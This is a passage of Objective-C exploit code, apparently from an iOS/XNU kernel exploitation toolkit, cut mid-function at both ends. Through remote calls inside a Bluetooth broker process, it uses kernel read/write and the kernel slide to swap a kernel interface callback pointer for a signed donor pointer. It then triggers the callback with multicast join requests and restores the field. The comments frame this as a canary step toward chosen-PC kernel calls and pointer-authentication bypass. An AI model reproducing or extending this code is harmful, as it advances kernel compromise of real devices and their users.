        multicastAddResult == 0 && multicastAddErrno == 0 &&
        multicastDeleteCall && multicastDeleteResult == 0 &&
        multicastAbsenceCall && multicastAbsenceResult == -1 &&
        multicastAbsenceErrno == ENOENT && multicastMembershipAbsent;
    report[@"callbackConsumptionMulticastMembershipAbsent"] = @(
        multicastMembershipAbsent);
    report[@"callbackConsumptionMulticastAddAttempted"] = @(
        multicastAddAttempted);
    report[@"callbackConsumptionMulticastBranchExact"] = @(
        multicastBranchExact);

    BOOL flagsReset = unicastAddAttempted && socketOpened &&
        remote_call_current_success();
    int flagsAfterResult = -1;
    int flagsAfterErrno = 0;
    BOOL flagsAfterCall = flagsReset && socketOpened &&
        remote_call_current_success() &&
        CNDPhysicalBluetoothSelectorRemoteIoctl(
            socketFD, SIOCGIFFLAGS, flagsRequestAddress, errnoAddress,
            @"callbackConsumptionFlagsAfter", report,
            &flagsRequest,
            &flagsAfterResult, &flagsAfterErrno);
    struct ifreq flagsAfterRequest = {0};
    BOOL flagsAfterRead = flagsAfterCall && flagsAfterResult == 0 &&
        remote_read(flagsRequestAddress, &flagsAfterRequest,
            sizeof(flagsAfterRequest));
    BOOL multicastFlagAfter = flagsAfterRead &&
        (flagsAfterRequest.ifr_flags & IFF_MULTICAST) != 0;
    BOOL flagsStable = flagsBeforeRead && flagsAfterRead &&
        flagsBeforeRequest.ifr_flags == flagsAfterRequest.ifr_flags;
    report[@"callbackConsumptionFlagsAfterRead"] = @(flagsAfterRead);
    report[@"callbackConsumptionInterfaceFlagsAfter"] = @(
        flagsAfterRead ? (uint16_t)flagsAfterRequest.ifr_flags : 0);
    report[@"callbackConsumptionMulticastFlagAfter"] = @(
        multicastFlagAfter);
    report[@"callbackConsumptionInterfaceFlagsStable"] = @(flagsStable);

    int socketCloseResult = -1;
    BOOL socketCloseCallHealthy = NO;
    if (socketOpened && remote_call_current_success()) {
        uint64_t rawClose = do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "close",
            (uint64_t)(uint32_t)socketFD, 0, 0, 0, 0, 0, 0, 0);
        socketCloseCallHealthy = remote_call_current_success();
        socketCloseResult =
            CNDPhysicalBluetoothSelectorRemoteIntResult(rawClose);
    }
    BOOL socketClosed = socketOpened && socketCloseCallHealthy &&
        socketCloseResult == 0;
    report[@"callbackConsumptionRemoteSocketCloseCallHealthy"] = @(
        socketCloseCallHealthy);
    report[@"callbackConsumptionRemoteSocketCloseResult"] = @(
        socketCloseResult);
    report[@"callbackConsumptionRemoteSocketClosed"] = @(socketClosed);

    NSMutableDictionary<NSString *, id> *postObservation =
        [NSMutableDictionary dictionary];
    BOOL postObserved =
        CNDPhysicalBluetoothSelectorObserveCreatedInterfaceCallback(
            expectedRegistryID, expectedBSDName, callerPID,
            postObservation, NULL, NULL);
    report[@"callbackConsumptionPostObservation"] = postObservation;
    NSString *afterIfnet = postObservation[
        @"createdInterfaceObservationBackingIfnet"];
    NSString *afterField = postObservation[
        @"createdInterfaceObservationCheckMultiField"];
    NSString *afterRaw = postObservation[
        @"createdInterfaceObservationCheckMultiRaw"];
    NSString *afterTarget = postObservation[
        @"createdInterfaceObservationCheckMultiTarget"];
    BOOL ifnetStable = postObserved && [beforeIfnet isEqual:afterIfnet];
    BOOL fieldStable = postObserved && [beforeField isEqual:afterField];
    BOOL rawStable = postObserved && [beforeRaw isEqual:afterRaw];
    BOOL targetStable = postObserved && [beforeTarget isEqual:afterTarget];
    report[@"callbackConsumptionPostObservationPassed"] = @(postObserved);
    report[@"callbackConsumptionIfnetStable"] = @(ifnetStable);
    report[@"callbackConsumptionCheckMultiFieldStable"] = @(fieldStable);
    report[@"callbackConsumptionCheckMultiRawStable"] = @(rawStable);
    report[@"callbackConsumptionCheckMultiTargetStable"] = @(targetStable);

    BOOL membershipCleanupComplete =
        (!unicastAddAttempted || unicastMembershipAbsent) &&
        (!multicastAddAttempted || multicastMembershipAbsent);
    BOOL postObservationCleanupComplete =
        ![postObservation[@"createdInterfaceObservationAttempted"] boolValue] ||
        [postObservation[
            @"createdInterfaceObservationServiceReleased"] boolValue];
    BOOL callbackConsumptionCleanupComplete =
        membershipCleanupComplete && (!socketOpened || socketClosed) &&
        postObservationCleanupComplete;
    BOOL consumptionProved = beforeObservationExact &&
        oneBitDifferential && socketOpened && bsdReadinessExact &&
        multicastFlagBefore &&
        unicastBranchExact && multicastBranchExact &&
        multicastFlagAfter && flagsStable && socketClosed && postObserved &&
        ifnetStable && fieldStable && rawStable && targetStable &&
        callbackConsumptionCleanupComplete;
    report[@"callbackConsumptionMembershipCleanupComplete"] = @(
        membershipCleanupComplete);
    report[@"callbackConsumptionPostObservationCleanupComplete"] = @(
        postObservationCleanupComplete);
    report[@"callbackConsumptionCleanupComplete"] = @(
        callbackConsumptionCleanupComplete);
    report[@"callbackConsumptionProved"] = @(consumptionProved);
    report[@"callbackConsumptionPreparationPassed"] = @(
        requestsWritten && beforeObservationExact && errnoAddressResolved &&
        socketOpened && bsdReadinessExact && multicastFlagBefore);
    if (lifecycleTimeline != nil) {
        [lifecycleTimeline addObject:
            CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
                @"post-callback-consumption", targetTask,
                targetConnection, expectedInterfaceObject)];
    }
    return consumptionProved;
#endif
}

static NSDictionary<NSString *, id> *
CNDPhysicalBluetoothSelectorMulticastGroupSnapshot(
    uint16_t ifindex, uint32_t groupNetworkOrder)
{
    /* route.h is private in the device SDK. These constants are pinned
     * to the checked XNU 12377.1.9 routing-message ABI. */
    enum { CND_RTM_IFINFO2 = 0x12, CND_RTM_NEWMADDR2 = 0x13,
           CND_RTAX_IFA = 5, CND_RTAX_MAX = 8 };
    NSMutableDictionary<NSString *, id> *result =
        [@{@"readOnly": @YES, @"snapshotComplete": @NO,
           @"targetGroupPresent": @NO, @"targetIfIndex": @(ifindex),
           @"targetGroupNetworkOrder":
               [NSString stringWithFormat:@"0x%08x", ntohl(groupNetworkOrder)]}
            mutableCopy];
    int mib[6] = {CTL_NET, PF_ROUTE, 0, AF_INET, NET_RT_IFLIST2, ifindex};
    size_t length = 0;
    if (sysctl(mib, 6, NULL, &length, NULL, 0) != 0) {
        result[@"sysctlErrno"] = @(errno);
        return result;
    }
    result[@"sysctlErrno"] = @0;
    result[@"snapshotBytes"] = @(length);
    if (length == 0 || length > (1U << 20)) {
        result[@"snapshotFailure"] = @"size-out-of-bounds";
        return result;
    }
    uint8_t *buffer = malloc(length);
    if (buffer == NULL) {
        result[@"sysctlErrno"] = @(ENOMEM);
        return result;
    }
    BOOL complete = sysctl(mib, 6, buffer, &length, NULL, 0) == 0;
    result[@"sysctlErrno"] = @(complete ? 0 : errno);
    NSUInteger matches = 0;
    BOOL interfaceSeen = NO;
    size_t offset = 0;
    while (complete && offset < length) {
        if (length - offset < 4) {
            complete = NO;
            break;
        }
        uint16_t messageLength = 0;
        memcpy(&messageLength, buffer + offset, sizeof(messageLength));
        uint8_t messageType = buffer[offset + 3];
        if (messageLength < 4 || messageLength > length - offset) {
            complete = NO;
            break;
        }
        if (messageType == CND_RTM_IFINFO2) {
            if (messageLength < sizeof(struct if_msghdr2)) {
                complete = NO;
                break;
            }
            const struct if_msghdr2 *ifinfo =
                (const struct if_msghdr2 *)(const void *)(buffer + offset);
            interfaceSeen |= ifinfo->ifm_index == ifindex;
        } else if (messageType == CND_RTM_NEWMADDR2) {
            if (messageLength < sizeof(struct ifma_msghdr2)) {
                complete = NO;
                break;
            }
            const struct ifma_msghdr2 *ifma =
                (const struct ifma_msghdr2 *)(const void *)(buffer + offset);
            size_t cursor = sizeof(*ifma);
            for (int index = 0; index < CND_RTAX_MAX; index++) {
                if ((ifma->ifmam_addrs & (1 << index)) == 0) continue;
                if (cursor + 2 > messageLength) {
                    complete = NO;
                    break;
                }
                const struct sockaddr *address =
                    (const struct sockaddr *)(const void *)(buffer + offset + cursor);
                size_t addressLength = address->sa_len;
                size_t alignedLength = (addressLength + 3U) & ~3U;
                if (addressLength < 2 || alignedLength > messageLength - cursor) {
                    complete = NO;
                    break;
                }
                if (ifma->ifmam_index == ifindex && index == CND_RTAX_IFA &&
                    address->sa_family == AF_INET &&
                    addressLength >= sizeof(struct sockaddr_in)) {
                    const struct sockaddr_in *inet =
                        (const struct sockaddr_in *)(const void *)address;
                    if (inet->sin_addr.s_addr == groupNetworkOrder) {
                        matches++;
                        result[@"targetGroupRefcount"] =
                            @(ifma->ifmam_refcount);
                    }
                }
                cursor += alignedLength;
            }
            if (!complete) break;
        }
        offset += messageLength;
    }
    free(buffer);
    result[@"interfaceSeen"] = @(interfaceSeen);
    result[@"snapshotComplete"] =
        @(complete && offset == length && interfaceSeen);
    result[@"targetGroupMatchCount"] = @(matches);
    result[@"targetGroupPresent"] = @(matches != 0);
    return result;
}

static BOOL CNDPhysicalBluetoothSelectorConsumeSignedDonorCallback(
    uint64_t remoteScratch, uint64_t expectedRegistryID,
    NSString *expectedBSDName, uint32_t nonce, pid_t callerPID,
    uint64_t targetTask, mach_port_name_t targetConnection,
    uint64_t expectedInterfaceObject, uint64_t expectedIfnet,
    CNDPhysicalBluetoothSelectorSignedDonorCanary *canary,
    NSMutableArray<NSDictionary<NSString *, id> *> *lifecycleTimeline,
    NSMutableDictionary<NSString *, id> *report)
{
#define CND_SCHEMA12_SET(_key, _value) report[@_key] = (_value)
    _Static_assert(
        CND_BT_SELECTOR_INDEX_MULTICAST_REQUEST_OFFSET +
                sizeof(struct group_req) <= CND_BT_SELECTOR_PAYLOAD_OFFSET,
        "selector multicast request must not overlap serialized properties");

    CND_SCHEMA12_SET("callbackConsumptionAttempted", @YES);
    CND_SCHEMA12_SET("callbackConsumptionRunsInsideTarget", @YES);
    CND_SCHEMA12_SET("callbackConsumptionTargetProcess",
        @CND_BT_BROKER_PROCESS);
    CND_SCHEMA12_SET("callbackConsumptionCallbackFieldWriteAttempted", @NO);
    CND_SCHEMA12_SET("callbackConsumptionKernelWriteAttempted", @NO);
    CND_SCHEMA12_SET("callbackConsumptionGlobalFieldWriteAttempted", @NO);
    CND_SCHEMA12_SET("callbackConsumptionProtectedStaticWriteAttempted", @NO);
    CND_SCHEMA12_SET("callbackConsumptionNameBasedIoctlAttempted", @NO);
    CND_SCHEMA12_SET("callbackConsumptionIndexNativeStrategy",
        @"AF_INET MCAST_JOIN_GROUP selects ifindex2ifnet directly");
    CND_SCHEMA12_SET("callbackConsumptionStaticPath",
        @"inp_join_group -> in_getmulti -> if_addmulti -> dlil_resolve_multi -> if_check_multi");
    CND_SCHEMA12_SET("callbackConsumptionClaimBoundary",
        @"Two distinct valid AF_INET groups on one exact ifindex are checked absent in the interface multicast list and rejected by the stock callback. One group succeeds while the mutable callback field contains the existing signed donor; the untouched control group must return EAFNOSUPPORT after exact restoration. Each group's request bytes remain identical across its own phases. This is one fixed-ABI chosen-existing-PC canary, not chosen registers, general kcall, RX admission, or a PAC oracle.");
    CND_SCHEMA12_SET("callbackConsumptionExpectedBaselineErrno",
        @(EAFNOSUPPORT));
    CND_SCHEMA12_SET("callbackConsumptionExpectedBaselineErrnoName",
        @"EAFNOSUPPORT");
    CND_SCHEMA12_SET("callbackConsumptionExpectedArmedResult", @0);
    CND_SCHEMA12_SET("callbackConsumptionExpectedAbsentErrno",
        @(EADDRNOTAVAIL));
    CND_SCHEMA12_SET("callbackConsumptionExpectedAbsentErrnoName",
        @"EADDRNOTAVAIL");

    NSString *beforeIfnet = report[
        @"createdInterfaceObservationBackingIfnet"];
    NSString *beforeField = report[
        @"createdInterfaceObservationCheckMultiField"];
    NSString *beforeRaw = report[
        @"createdInterfaceObservationCheckMultiRaw"];
    NSString *beforeTarget = report[
        @"createdInterfaceObservationCheckMultiTarget"];
    NSString *expectedField = canary
        ? CNDPhysicalBluetoothBrokerHex(canary->callbackFieldAddress) : @"";
    NSString *expectedRaw = canary
        ? CNDPhysicalBluetoothBrokerHex(canary->originalRaw) : @"";
    NSString *expectedTarget = CNDPhysicalBluetoothBrokerHex(
        CNDPhysicalBluetoothSelectorStaticEtherCheckMulti + g_kernel_slide);
    BOOL beforeObservationExact = canary && canary->snapshotCaptured &&
        [report[@"createdInterfaceStockCheckMultiObserved"] boolValue] &&
        [beforeIfnet isEqualToString:
            CNDPhysicalBluetoothBrokerHex(expectedIfnet)] &&
        [beforeField isEqualToString:expectedField] &&
        [beforeRaw isEqualToString:expectedRaw] &&
        [beforeTarget isEqualToString:expectedTarget];
    CND_SCHEMA12_SET("callbackConsumptionBeforeObservationExact",
        @(beforeObservationExact));
    CND_SCHEMA12_SET("callbackConsumptionBeforeIfnet", beforeIfnet ?: @"");
    CND_SCHEMA12_SET("callbackConsumptionBeforeCheckMultiField",
        beforeField ?: @"");
    CND_SCHEMA12_SET("callbackConsumptionBeforeCheckMultiRaw",
        beforeRaw ?: @"");
    CND_SCHEMA12_SET("callbackConsumptionBeforeCheckMultiTarget",
        beforeTarget ?: @"");

    NSDictionary<NSString *, id> *lookupBefore =
        CNDPhysicalBluetoothSelectorCaptureIfnetLookupJoin(
            @"before-signed-donor-trigger", expectedIfnet,
            expectedBSDName);
    CND_SCHEMA12_SET("callbackConsumptionIfnetLookupJoinBefore",
        lookupBefore);
    BOOL lookupBeforeExact = [lookupBefore[@"lookupJoinExact"] boolValue];
    BOOL parserAmbiguous =
        [lookupBefore[@"ifunitParserAmbiguous"] boolValue];
    BOOL nameBasedAddressable =
        [lookupBefore[@"nameBasedIfreqAddressable"] boolValue];
    BOOL multicastFlagBefore =
        [lookupBefore[@"ifFlagsMulticast"] boolValue];
    BOOL pfInetBucketEmptyBefore =
        [lookupBefore[@"pfInetProtocolBucketEmpty"] boolValue];
    uint16_t ifnetIndex =
        (uint16_t)[lookupBefore[@"ifIndex"] unsignedIntValue];
    BOOL indexIdentityExact = lookupBeforeExact && parserAmbiguous &&
        !nameBasedAddressable && multicastFlagBefore &&
        pfInetBucketEmptyBefore && ifnetIndex != 0;
    CND_SCHEMA12_SET("callbackConsumptionIfunitParserAmbiguous",
        @(parserAmbiguous));
    CND_SCHEMA12_SET("callbackConsumptionNameBasedIfreqAddressable",
        @(nameBasedAddressable));
    CND_SCHEMA12_SET("callbackConsumptionIfIndex", @(ifnetIndex));
    CND_SCHEMA12_SET("callbackConsumptionMulticastFlagBefore",
        @(multicastFlagBefore));
    CND_SCHEMA12_SET("callbackConsumptionPFInetBucketEmptyBefore",
        @(pfInetBucketEmptyBefore));
    CND_SCHEMA12_SET("callbackConsumptionIndexIdentityExact",
        @(indexIdentityExact));
    if (lifecycleTimeline != nil) {
        [lifecycleTimeline addObject:
            CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
                @"pre-signed-donor-trigger", targetTask,
                targetConnection, expectedInterfaceObject)];
    }

    struct group_req request = {0};
    request.gr_interface = ifnetIndex;
    struct sockaddr_in *group =
        (struct sockaddr_in *)(void *)&request.gr_group;
    group->sin_len = sizeof(*group);
    group->sin_family = AF_INET;
    uint32_t multicastHostAddress = UINT32_C(0xeffe0000) |
        (nonce & UINT32_C(0x0000ffff));
    group->sin_addr.s_addr = htonl(multicastHostAddress);
    struct group_req controlRequest = request;
    uint32_t controlHostAddress = multicastHostAddress ^ UINT32_C(0x00008000);
    struct sockaddr_in *controlGroup =
        (struct sockaddr_in *)(void *)&controlRequest.gr_group;
    controlGroup->sin_addr.s_addr = htonl(controlHostAddress);
    uint64_t requestAddress = remoteScratch +
        CND_BT_SELECTOR_INDEX_MULTICAST_REQUEST_OFFSET;
    BOOL requestShapeExact = remoteScratch != 0 &&
        remoteScratch != UINT64_MAX && expectedRegistryID != 0 &&
        IN_MULTICAST(multicastHostAddress) &&
        IN_MULTICAST(controlHostAddress) &&
        controlHostAddress != multicastHostAddress &&
        memcmp(&request, &controlRequest, sizeof(request)) != 0;
    CND_SCHEMA12_SET("callbackConsumptionRequestAddress",
        CNDPhysicalBluetoothBrokerHex(requestAddress));
    CND_SCHEMA12_SET("callbackConsumptionRequestLength",
        @(sizeof(request)));
    CND_SCHEMA12_SET("callbackConsumptionGroupHostOrder",
        ([NSString stringWithFormat:@"0x%08x", multicastHostAddress]));
    CND_SCHEMA12_SET("callbackConsumptionControlGroupHostOrder",
        ([NSString stringWithFormat:@"0x%08x", controlHostAddress]));
    CND_SCHEMA12_SET("callbackConsumptionRequestShapeExact",
        @(requestShapeExact));
    CND_SCHEMA12_SET("callbackConsumptionIdenticalRequestEveryPhase", @NO);
    CND_SCHEMA12_SET("callbackConsumptionEachGroupRequestStable", @YES);

    NSDictionary<NSString *, id> *armedGroupBefore = requestShapeExact &&
        indexIdentityExact ? CNDPhysicalBluetoothSelectorMulticastGroupSnapshot(
            ifnetIndex, group->sin_addr.s_addr) : @{};
    NSDictionary<NSString *, id> *controlGroupBefore = requestShapeExact &&
        indexIdentityExact ? CNDPhysicalBluetoothSelectorMulticastGroupSnapshot(
            ifnetIndex, controlGroup->sin_addr.s_addr) : @{};
    BOOL groupsFreshBefore =
        [armedGroupBefore[@"snapshotComplete"] boolValue] &&
        ![armedGroupBefore[@"targetGroupPresent"] boolValue] &&
        [controlGroupBefore[@"snapshotComplete"] boolValue] &&
        ![controlGroupBefore[@"targetGroupPresent"] boolValue];
    CND_SCHEMA12_SET("callbackConsumptionArmedGroupBefore", armedGroupBefore);
    CND_SCHEMA12_SET("callbackConsumptionControlGroupBefore", controlGroupBefore);
    CND_SCHEMA12_SET("callbackConsumptionGroupsFreshBefore", @(groupsFreshBefore));

    uint64_t errnoAddress = requestShapeExact && beforeObservationExact &&
        indexIdentityExact ? do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "__error",
            0, 0, 0, 0, 0, 0, 0, 0) : 0;
    BOOL errnoAddressResolved = errnoAddress != 0 &&
        remote_call_current_success();
    CND_SCHEMA12_SET("callbackConsumptionRemoteErrnoAddressResolved",
        @(errnoAddressResolved));

    int socketFD = -1;
    int socketErrno = 0;
    BOOL socketCallHealthy = NO;
    if (errnoAddressResolved) {
        int zero = 0;
        BOOL errnoCleared = remote_write(
            errnoAddress, &zero, sizeof(zero));
        uint64_t rawSocket = errnoCleared ? do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "socket",
            AF_INET, SOCK_DGRAM, 0, 0, 0, 0, 0, 0) : UINT64_MAX;
        socketCallHealthy = errnoCleared && remote_call_current_success();
        socketFD = CNDPhysicalBluetoothSelectorRemoteIntResult(rawSocket);
        if (socketCallHealthy && socketFD < 0) {
            (void)remote_read(errnoAddress, &socketErrno,
                sizeof(socketErrno));
        }
    }
    BOOL socketOpened = socketCallHealthy && socketFD >= 0;
    CND_SCHEMA12_SET("callbackConsumptionRemoteSocketCallHealthy",
        @(socketCallHealthy));
    CND_SCHEMA12_SET("callbackConsumptionRemoteSocketFD", @(socketFD));
    CND_SCHEMA12_SET("callbackConsumptionRemoteSocketErrno", @(socketErrno));
    CND_SCHEMA12_SET("callbackConsumptionRemoteSocketOpened",
        @(socketOpened));

    BOOL preparationPassed = beforeObservationExact && indexIdentityExact &&
        requestShapeExact && groupsFreshBefore && errnoAddressResolved &&
        socketOpened;
    CND_SCHEMA12_SET("callbackConsumptionPreparationPassed",
        @(preparationPassed));

    int baselineResult = -1;
    int baselineErrno = 0;
    BOOL baselineCall = preparationPassed &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_JOIN_GROUP,
            requestAddress, sizeof(request), errnoAddress,
            @"callbackConsumptionBaselineJoin", report,
            &request, &baselineResult, &baselineErrno);
    BOOL baselineExact = baselineCall && baselineResult == -1 &&
        baselineErrno == EAFNOSUPPORT;
    CND_SCHEMA12_SET("callbackConsumptionBaselineExact", @(baselineExact));

    int baselineLeaveResult = -1;
    int baselineLeaveErrno = 0;
    BOOL baselineLeaveCall = baselineExact &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_LEAVE_GROUP,
            requestAddress, sizeof(request), errnoAddress,
            @"callbackConsumptionBaselineLeave", report,
            &request, &baselineLeaveResult, &baselineLeaveErrno);
    BOOL baselineMembershipAbsent = baselineLeaveCall &&
        baselineLeaveResult == -1 &&
        baselineLeaveErrno == EADDRNOTAVAIL;
    CND_SCHEMA12_SET("callbackConsumptionBaselineMembershipAbsent",
        @(baselineMembershipAbsent));

    int controlBaselineResult = -1;
    int controlBaselineErrno = 0;
    BOOL controlBaselineCall = baselineMembershipAbsent &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_JOIN_GROUP,
            requestAddress, sizeof(controlRequest), errnoAddress,
            @"callbackConsumptionControlBaselineJoin", report,
            &controlRequest, &controlBaselineResult, &controlBaselineErrno);
    BOOL controlBaselineExact = controlBaselineCall &&
        controlBaselineResult == -1 &&
        controlBaselineErrno == EAFNOSUPPORT;
    CND_SCHEMA12_SET("callbackConsumptionControlBaselineExact",
        @(controlBaselineExact));
    int controlBaselineLeaveResult = -1;
    int controlBaselineLeaveErrno = 0;
    BOOL controlBaselineLeaveCall = controlBaselineExact &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_LEAVE_GROUP,
            requestAddress, sizeof(controlRequest), errnoAddress,
            @"callbackConsumptionControlBaselineLeave", report,
            &controlRequest, &controlBaselineLeaveResult,
            &controlBaselineLeaveErrno);
    BOOL controlBaselineMembershipAbsent = controlBaselineLeaveCall &&
        controlBaselineLeaveResult == -1 &&
        controlBaselineLeaveErrno == EADDRNOTAVAIL;
    CND_SCHEMA12_SET("callbackConsumptionControlBaselineMembershipAbsent",
        @(controlBaselineMembershipAbsent));

    BOOL donorArmed = baselineExact && baselineMembershipAbsent &&
        controlBaselineExact && controlBaselineMembershipAbsent &&
        CNDPhysicalBluetoothSelectorArmSignedDonorCanary(canary, report);
    CND_SCHEMA12_SET("callbackConsumptionCallbackFieldWriteAttempted",
        @(canary && canary->writeAttempted));
    CND_SCHEMA12_SET("callbackConsumptionKernelWriteAttempted",
        @(canary && canary->writeAttempted));
    CND_SCHEMA12_SET("callbackTriggerAttempted", @(donorArmed));
    CND_SCHEMA12_SET("callbackInvocationAttempted", @(donorArmed));

    int armedResult = -1;
    int armedErrno = 0;
    BOOL armedCall = donorArmed && remote_call_current_success() &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_JOIN_GROUP,
            requestAddress, sizeof(request), errnoAddress,
            @"callbackConsumptionArmedJoin", report,
            &request, &armedResult, &armedErrno);
    BOOL armedResultExact = armedCall && armedResult == 0 && armedErrno == 0;
    CND_SCHEMA12_SET("callbackConsumptionArmedResultExact",
        @(armedResultExact));

    int armedLeaveResult = -1;
    int armedLeaveErrno = 0;
    BOOL armedLeaveCall = armedResultExact && remote_call_current_success() &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_LEAVE_GROUP,
            requestAddress, sizeof(request), errnoAddress,
            @"callbackConsumptionArmedLeave", report,
            &request, &armedLeaveResult, &armedLeaveErrno);
    BOOL armedLeaveExact = armedLeaveCall &&
        armedLeaveResult == 0 && armedLeaveErrno == 0;
    CND_SCHEMA12_SET("callbackConsumptionArmedLeaveExact",
        @(armedLeaveExact));

    int armedAbsenceResult = -1;
    int armedAbsenceErrno = 0;
    BOOL armedAbsenceCall = armedLeaveExact &&
        remote_call_current_success() &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_LEAVE_GROUP,
            requestAddress, sizeof(request), errnoAddress,
            @"callbackConsumptionArmedAbsence", report,
            &request, &armedAbsenceResult, &armedAbsenceErrno);
    BOOL armedMembershipAbsent = armedAbsenceCall &&
        armedAbsenceResult == -1 &&
        armedAbsenceErrno == EADDRNOTAVAIL;
    CND_SCHEMA12_SET("callbackConsumptionArmedMembershipAbsent",
        @(armedMembershipAbsent));

    /* This repair is not gated on RemoteCall health. Once the heap field may
     * have changed, exact checked-KRW restoration happens before any further
     * target-side action or local observation. */
    BOOL immediateRestored = canary && canary->snapshotCaptured &&
        CNDPhysicalBluetoothSelectorRestoreSignedDonorCanary(
            canary, @"Immediate", report);
    CND_SCHEMA12_SET("callbackFieldRestoredBeforePostRestoreTrigger",
        @(immediateRestored));
    CND_SCHEMA12_SET("callbackFieldRestoredBeforePostObservation",
        @(immediateRestored));

    NSDictionary<NSString *, id> *armedGroupAfterLeave = immediateRestored &&
        armedMembershipAbsent ?
            CNDPhysicalBluetoothSelectorMulticastGroupSnapshot(
                ifnetIndex, group->sin_addr.s_addr) : @{};
    NSDictionary<NSString *, id> *controlGroupBeforeRestoredJoin =
        immediateRestored && armedMembershipAbsent ?
            CNDPhysicalBluetoothSelectorMulticastGroupSnapshot(
                ifnetIndex, controlGroup->sin_addr.s_addr) : @{};
    BOOL controlGroupStillFresh =
        [controlGroupBeforeRestoredJoin[@"snapshotComplete"] boolValue] &&
        ![controlGroupBeforeRestoredJoin[@"targetGroupPresent"] boolValue];
    BOOL armedGroupAfterLeaveObserved =
        [armedGroupAfterLeave[@"snapshotComplete"] boolValue];
    CND_SCHEMA12_SET("callbackConsumptionArmedGroupAfterLeave",
        armedGroupAfterLeave);
    CND_SCHEMA12_SET("callbackConsumptionControlGroupBeforeRestoredJoin",
        controlGroupBeforeRestoredJoin);
    CND_SCHEMA12_SET("callbackConsumptionControlGroupStillFresh",
        @(controlGroupStillFresh));
    CND_SCHEMA12_SET("callbackConsumptionArmedGroupAfterLeaveObserved",
        @(armedGroupAfterLeaveObserved));

    int postRestoreResult = -1;
    int postRestoreErrno = 0;
    BOOL postRestoreCall = immediateRestored && controlGroupStillFresh &&
        remote_call_current_success() &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_JOIN_GROUP,
            requestAddress, sizeof(controlRequest), errnoAddress,
            @"callbackConsumptionPostRestoreJoin", report,
            &controlRequest, &postRestoreResult, &postRestoreErrno);
    BOOL postRestoreExact = postRestoreCall && postRestoreResult == -1 &&
        postRestoreErrno == EAFNOSUPPORT;
    CND_SCHEMA12_SET("callbackConsumptionPostRestoreExact",
        @(postRestoreExact));

    int postRestoreLeaveResult = -1;
    int postRestoreLeaveErrno = 0;
    BOOL postRestoreLeaveCall = postRestoreCall &&
        (postRestoreExact || postRestoreResult == 0) &&
        remote_call_current_success() &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_LEAVE_GROUP,
            requestAddress, sizeof(controlRequest), errnoAddress,
            @"callbackConsumptionPostRestoreLeave", report,
            &controlRequest, &postRestoreLeaveResult, &postRestoreLeaveErrno);
    BOOL postRestoreUnexpectedJoinRemoved = postRestoreCall &&
        postRestoreResult == 0 && postRestoreLeaveCall &&
        postRestoreLeaveResult == 0 && postRestoreLeaveErrno == 0;
    CND_SCHEMA12_SET("callbackConsumptionPostRestoreUnexpectedJoinRemoved",
        @(postRestoreUnexpectedJoinRemoved));
    int postRestoreAbsenceResult = -1;
    int postRestoreAbsenceErrno = 0;
    BOOL postRestoreAbsenceCall = postRestoreUnexpectedJoinRemoved &&
        remote_call_current_success() &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_LEAVE_GROUP,
            requestAddress, sizeof(controlRequest), errnoAddress,
            @"callbackConsumptionPostRestoreAbsence", report,
            &controlRequest, &postRestoreAbsenceResult,
            &postRestoreAbsenceErrno);
    BOOL postRestoreMembershipAbsent = (postRestoreExact &&
        postRestoreLeaveCall &&
        postRestoreLeaveResult == -1 &&
        postRestoreLeaveErrno == EADDRNOTAVAIL) ||
        (postRestoreAbsenceCall && postRestoreAbsenceResult == -1 &&
        postRestoreAbsenceErrno == EADDRNOTAVAIL);
    CND_SCHEMA12_SET("callbackConsumptionPostRestoreMembershipAbsent",
        @(postRestoreMembershipAbsent));

    NSDictionary<NSString *, id> *controlGroupAfter = immediateRestored &&
        postRestoreMembershipAbsent ?
            CNDPhysicalBluetoothSelectorMulticastGroupSnapshot(
                ifnetIndex, controlGroup->sin_addr.s_addr) : @{};
    BOOL controlGroupInterfaceAbsentAfter =
        [controlGroupAfter[@"snapshotComplete"] boolValue] &&
        ![controlGroupAfter[@"targetGroupPresent"] boolValue];
    CND_SCHEMA12_SET("callbackConsumptionControlGroupAfter", controlGroupAfter);
    CND_SCHEMA12_SET("callbackConsumptionControlGroupInterfaceAbsentAfter",
        @(controlGroupInterfaceAbsentAfter));

    if (lifecycleTimeline != nil) {
        [lifecycleTimeline addObject:
            CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
                @"post-signed-donor-trigger", targetTask,
                targetConnection, expectedInterfaceObject)];
    }
    NSDictionary<NSString *, id> *lookupAfter =
        CNDPhysicalBluetoothSelectorCaptureIfnetLookupJoin(
            @"after-signed-donor-trigger", expectedIfnet,
            expectedBSDName);
    CND_SCHEMA12_SET("callbackConsumptionIfnetLookupJoinAfter", lookupAfter);
    BOOL lookupAfterExact = [lookupAfter[@"lookupJoinExact"] boolValue];
    BOOL indexStable =
        (uint16_t)[lookupAfter[@"ifIndex"] unsignedIntValue] == ifnetIndex;
    BOOL parserAmbiguousAfter =
        [lookupAfter[@"ifunitParserAmbiguous"] boolValue];
    BOOL multicastFlagAfter =
        [lookupAfter[@"ifFlagsMulticast"] boolValue];
    BOOL pfInetBucketEmptyAfter =
        [lookupAfter[@"pfInetProtocolBucketEmpty"] boolValue];
    BOOL indexIdentityStable = lookupAfterExact && indexStable &&
        parserAmbiguousAfter && multicastFlagAfter &&
        pfInetBucketEmptyAfter;
